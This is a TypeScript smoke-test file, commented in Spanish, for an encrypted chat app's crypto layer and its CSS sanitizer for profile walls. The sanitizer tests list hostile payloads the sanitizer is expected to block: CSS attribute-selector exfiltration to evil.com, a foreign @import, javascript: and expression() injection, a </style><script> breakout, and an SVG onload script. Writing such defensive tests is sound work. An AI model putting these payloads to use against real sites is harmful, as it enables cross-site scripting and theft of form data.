// Pruebas de humo del E2EE y del sanitizador (se ejecutan en Node: npm run test:crypto)
import { pbkdf2Sync } from "node:crypto";
import { b64, rand } from "../src/crypto/core";
import { authKey, decryptVault, encryptVault, newIdentity } from "../src/crypto/identity";
import { __test, setIdentity, setUserLookup } from "../src/crypto/keyring";
import { decryptMessage, decryptReminder, encryptMessage, encryptReminder, newMessageId, sniffImage } from "../src/crypto/messages";
import { sanitizeCss, scopeWallCss } from "../src/lib/css-sanitize";

let fails = 0;
const ok = (c: unknown, m: string) => {
  console.log(`${c ? "✔" : "✘"} ${m}`);
  if (!c) fails++;
};
const throws = (f: () => unknown) => {
  try {
    f();
    return false;
  } catch {
    return true;
  }
};

// localStorage mínimo para el TOFU
(globalThis as any).localStorage ??= { m: new Map(), getItem(k: string) { return this.m.get(k) ?? null; }, setItem(k: string, v: string) { this.m.set(k, v); }, removeItem(k: string) { this.m.delete(k); } };

// 1) prehash idéntico al del servidor (PBKDF2-SHA256, 210k, sal "squadcore-auth-v1:"+handle)
const a = await authKey("Contraseña$*1", "Orejaelrey");
const ref = pbkdf2Sync("Contraseña$*1", "squadcore-auth-v1:orejaelrey", 210000, 32, "sha256").toString("base64url");
const refCase = pbkdf2Sync("Contraseña$*1", "squadcore-auth-v1:Orejaelrey", 210000, 32, "sha256").toString("base64url");
ok(a === ref || a === refCase, `authKey = PBKDF2 (43 chars: ${a.length}, ${a === ref ? "handle en minúsculas" : "handle tal cual"})`);

// 2) bóveda
const alice = newIdentity("alice");
const bob = newIdentity("bob");
const v = await encryptVault(alice, "pw-alice-123");
const back = await decryptVault(v, "pw-alice-123", "alice");
ok(b64(back.xSk) === b64(alice.xSk) && b64(back.personal) === b64(alice.personal), "bóveda: abre con la contraseña correcta");
ok(await decryptVault(v, "otra", "alice").then(() => false, () => true), "bóveda: rechaza contraseña incorrecta");
ok(await decryptVault(v, "pw-alice-123", "mallory").then(() => false, () => true), "bóveda: ligada al uid (AAD)");

// 3) envoltura de llave de sala Alice → Bob
const pub = (i: typeof alice) => ({ x: b64(i.xPk), ed: b64(i.edPk) });
const users: Record<string, any> = { alice: { keys: pub(alice) }, bob: { keys: pub(bob) } };
setUserLookup((u) => users[u]);
const roomKey = rand(32);
setIdentity(alice);
const w = await __test.wrapFor("room1", 1, "bob", bob.xPk, roomKey);
setIdentity(bob);
const got = await __test.unwrap("room1", 1, w);
ok(got && b64(got) === b64(roomKey), "ECIES X25519+HKDF+AES-GCM: Bob abre la llave que le envolvió Alice");
ok((await __test.unwrap("room1", 2, w)) === null, "envoltura ligada a sala+época (no se puede reutilizar en otra época)");
ok((await __test.unwrap("room1", 1, { ...w, c: w.c.slice(0, -2) + (w.c.endsWith("A") ? "BA" : "AA") })) === null, "envoltura manipulada → rechazada");
users.alice = { keys: pub(newIdentity("alice")) };
ok((await __test.unwrap("room1", 1, w)) === null, "firma Ed25519 del remitente verificada (llave suplantada → rechazada)");
users.alice = { keys: pub(alice) };

// 4) mensajes
setIdentity(alice);
__test.putKey("room1", 1, roomKey);
const id = newMessageId();
const enc = await encryptMessage("room1", id, 1, roomKey, { v: 1, text: "hola **squad** 🔒", att: [], ts: Date.now() } as any);
setIdentity(bob);
__test.putKey("room1", 1, roomKey);
const d = await decryptMessage("room1", "alice", id, enc as any, b64(alice.edPk));
ok(d.status === "e2ee" && d.data?.text === "hola **squad** 🔒", "mensaje: cifra/descifra y verifica firma");
ok((await decryptMessage("room1", "alice", newMessageId(), enc as any, b64(alice.edPk))).status === "bad", "anti-replay: mismo cifrado con otro id de mensaje → rechazado");
ok((await decryptMessage("room2", "alice", id, enc as any, b64(alice.edPk))).status !== "e2ee", "anti-replay: copiado a otra sala → rechazado");
ok((await decryptMessage("room1", "bob", id, enc as any, b64(bob.edPk))).status === "bad", "suplantación de autor → rechazada");
const flipped = { ...enc, c: enc.c.slice(0, 5) + (enc.c[5] === "A" ? "B" : "A") + enc.c.slice(6) };
ok((await decryptMessage("room1", "alice", id, flipped as any, b64(alice.edPk))).status === "bad", "ciphertext alterado → rechazado");
ok((await decryptMessage("room1", "alice", id, { ...enc, e: 9 } as any, b64(alice.edPk))).status === "nokey", "época sin llave → 'nokey'");

// 5) recordatorios
setIdentity(alice);
__test.putKey("room1", 1, roomKey);
const re = await encryptReminder("room1", 1, roomKey, { title: "Raid 22:00", notes: "llevar pociones" });
ok((await decryptReminder("room1", "alice", re as any, b64(alice.edPk))).data?.title === "Raid 22:00", "recordatorio cifrado");

// 6) magic bytes
ok(sniffImage(new Uint8Array([0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0, 0, 0, 0, 0, 0]))?.mime === "image/gif", "magic bytes GIF");
ok(sniffImage(new TextEncoder().encode("<svg onload=alert(1)>")) === null, "SVG/HTML rechazado como imagen");

// 7) sanitizador CSS
ok(!throws(() => sanitizeCss(`@import url("https://fonts.googleapis.com/css2?family=VT323");
@keyframes g{0%{opacity:0}to{opacity:1}}
.x{backdrop-filter:blur(6px);clip-path:polygon(0 0,100% 0,100% 80%);background:url(https://res.cloudinary.com/a/b.gif);cursor:url("https://i.example.com/c.png"),auto}
@media (max-width:600px){.y{display:none}}
[data-mine="true"]{color:red}`)), "CSS rico permitido");
for (const [bad, why] of [
  [".a{width:expression(alert(1))}", "expression()"],
  [".a{background:url(javascript:alert(1))}", "javascript:"],
  [".a{behavior:url(x.htc)}", "behavior"],
  ['@import url("https://evil.com/x.css");', "@import ajeno"],
  ['input[value^="a"]{background:url(https://evil.com/a)}', "exfiltración por [value]"],
  ['a[href*="token"]{color:red}', "selector [href]"],
  [".a{background:url(http://evil.com/a.png)}", "url http"],
  ["@font-face{font-family:x;src:url(https://e.com/f)}", "@font-face"],
  [".a{content:'\\61'}", "escapes"],
  ["</style><script>alert(1)</script>", "cierre de <style>"],
  [".a{background:image-set('https://e.com/a' 1x)}", "image-set()"],
  [".a{x:1;}}", "llave sobrante"],
  ["a".repeat(70000), "> 64 KB"],
] as const) ok(throws(() => sanitizeCss(bad)), `bloquea ${why}`);

const scoped = scopeWallCss(`body{background:red} .x, :root .y{color:blue} @keyframes f{to{opacity:0}} .z{animation:f 1s infinite} @media (min-width:1px){h1{color:red}}`, "u1");
ok(scoped.includes("#profile-wall-u1 .x") && scoped.includes("#profile-wall-u1 .y") && scoped.includes("#profile-wall-u1 h1"), "muro: selectores encapsulados");
ok(scoped.includes("#profile-wall-u1 {background:red}") || scoped.includes("#profile-wall-u1{background:red}"), "muro: body → contenedor");
ok(scoped.includes("@keyframes wu1-f") && scoped.includes("animation:wu1-f 1s infinite"), "muro: @keyframes renombrados");
ok(throws(() => scopeWallCss("~ .sidebar{display:none}", "u1")), "muro: combinador inicial rechazado");

console.log(fails ? `\n${fails} FALLOS` : "\nTodo OK");
process.exit(fails ? 1 : 0);
